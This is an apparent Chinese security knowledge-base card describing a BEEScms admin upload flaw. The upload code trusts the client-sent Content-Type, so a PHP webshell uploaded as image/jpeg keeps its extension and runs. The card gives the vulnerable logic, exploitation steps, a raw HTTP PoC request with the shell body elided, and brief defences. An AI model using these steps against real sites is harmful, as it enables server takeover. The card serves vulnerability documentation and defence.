---
id: web-generic-file-upload-beescms-admin-upload-content-type-trust
title: BEEScms admin/upload.php 仅校验 $_FILES type：改 Content-Type 为 image/jpeg 上传 PHP 并保留扩展名
type: scenario
domain: web
path: web/generic/file-upload
technique: beescms-upload-content-type-trust
tags:
- php
- file-upload
- webshell
- beescms
- mime-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V865
  verified_at: '2026-11-16T16:54:55+08:00'
  notes: '已对照原文与23张图核对：图04/05 fun.php up_img 只用 in_array(strtolower($file[''type'']),$type) 校验 Content-Type、图03 白名单 image/gif/jpeg/png/jpg/bmp/pjpeg、图07 改 Content-Type: image/jpeg 上传 shell-1.php 成功且响应回显 img/20210709114223806.php、图08 冰蝎连接 /BEES_V4.0/upload/img/...php 执行 phpinfo、图05 命名 date(''YmdHis'').rand(1,10000)+原始扩展名 均一致。已修正响应 JS 路径表述并补充原文环境 BEES_V4.0/PHP5.6.9（仅为测试环境，未设 affected_versions）。与通用 content-type trust 卡为产品实例补充，既有卡未覆盖 BEEScms 端点，非同链。会话覆盖与两处后台 SQLi 已有 verified BEEScms 专项卡，作者跳过正确。无 CVE、无 sources/source_url；未复跑'
url: /docs/web/generic/file-upload/web-generic-file-upload-beescms-admin-upload-content-type-trust/
draft: false
kb_aliases:
- BEEScms 后台任意上传
- up_img Content-Type 绕过
- upload/img webshell
---

## 一句话结论

BEEScms 的 `admin/upload.php` 调用 `up_img()`，只把 `$_FILES['up']['type']`（请求里的 Content-Type）小写后与图片类型白名单比较；把上传包的 Content-Type 改为 image/jpeg，即可让 `shell-1.php` 落到 `upload/img/`，文件名保留原始 `.php` 扩展名并被解析。

## 原理

- `up_img($file,$size,$type,...)` 中 `$file_type=$file['type']; if(!in_array(strtolower($file_type),$type)){ msg('上传图片格式不正确'); }`，即信任客户端声明的 MIME。
- 保存名由 `date('YmdHis').rand(1,10000)` 生成，再拼上 `pathinfo($_FILES['up']['name'])['extension']`——扩展名仍来自原始文件名，`.php` 被保留。
- 落点 `upload/img/` 位于 CMS 安装目录（原文 `/BEES_V4.0/`）下，Web 可直接访问，PHP 直接解析（原文图08 以冰蝎连接成功）。
- 原文测试环境：BEEScms `BEES_V4.0`（安装路径 `/BEES_V4.0/`）、PHP 5.6.9 + Apache 2.4.39；原文未声明受影响版本区间，故本卡不设 affected_versions。

## 触发条件

- 进入后台上传页（或通过 [[web-generic-auth-beescms-extract-post-session-overwrite]] 伪造会话）；`upload/img` 可写且解析 PHP。

## 利用步骤

1. POST `admin/upload.php`，multipart 字段 `up`，filename `shell-1.php`，Content-Type 改为 `image/jpeg`。
2. 响应 JS 回显 `img/<date><rand>.php`（相对 `upload/`，完整 URL 为 `/BEES_V4.0/upload/img/<date><rand>.php`）。
3. 访问该 URL，冰蝎/蚁剑连接执行。

## PoC

```http
POST /admin/upload.php HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="up"; filename="shell-1.php"
Content-Type: image/jpeg

<?php ... ?>
------x--
```

## 变体与关联

- 通用技术见 [[web-generic-file-upload-content-type-trust-bypass]]；后台准入见 [[web-generic-auth-beescms-extract-post-session-overwrite]]。

## 检测与防御

- 服务端用文件头/真实类型校验；扩展名白名单；上传目录禁解析。
